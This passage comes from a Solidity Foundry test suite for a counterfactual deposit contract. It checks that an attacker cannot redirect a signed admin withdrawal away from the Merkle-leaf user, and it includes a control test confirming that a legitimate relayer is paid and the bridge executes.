        bytes32 root = merkle.getRoot(leaves);
        bytes32[] memory proof = merkle.getProof(leaves, 0);
        address clone = factory.deploy(keccak256("wd"), root);
        usdc.mint(clone, 100e6);

        uint256 amount = 50e6;
        uint256 deadline = block.timestamp + 3600;
        bytes32 nonce = keccak256("w1");
        bytes32 structHash = keccak256(
            abi.encode(
                keccak256("SignedWithdraw(address depositAddress,address token,uint256 amount,bytes32 nonce,uint256 deadline)"),
                clone,
                address(usdc),
                amount,
                nonce,
                deadline
            )
        );
        bytes32 dom = keccak256(
            abi.encode(
                EIP712_DOMAIN_TYPEHASH,
                keccak256("AdminWithdrawManager"),
                keccak256("v1.0.0"),
                block.chainid,
                address(manager)
            )
        );
        bytes memory sig = _sign(signerPk, dom, structHash);

        // Attacker calls it; the recipient is forced to the leaf `user`, not the attacker.
        vm.prank(attacker);
        manager.signedWithdrawToUser(clone, address(withdrawImpl), wp, address(usdc), amount, proof, nonce, deadline, sig);

        assertEq(usdc.balanceOf(wdUser), amount, "funds go to leaf user");
        assertEq(usdc.balanceOf(attacker), 0, "attacker cannot redirect");
    }

    // ---------- 19. Control: legitimate intended execution still succeeds ----------
    function test_vanilla_intendedRecipient_succeeds() public {
        bytes memory route = _vanillaRoute();
        (address proxy, bytes32[] memory proof) = _deploy(route, address(vanillaImpl));
        uint256 fee = 1e6;
        bytes memory honest = _vanillaSubmitter(proxy, route, 100e6, fee, N1, uint32(block.timestamp) + 3600, relayer);
        vm.prank(user);
        usdc.transfer(proxy, 100e6);

        vm.prank(relayer);
        ICounterfactualDeposit(proxy).execute(address(vanillaImpl), route, honest, proof);
        assertEq(usdc.balanceOf(relayer), fee, "intended relayer paid");
        assertEq(messenger.lastAmount(), 100e6 - fee, "bridge executed");
    }
}
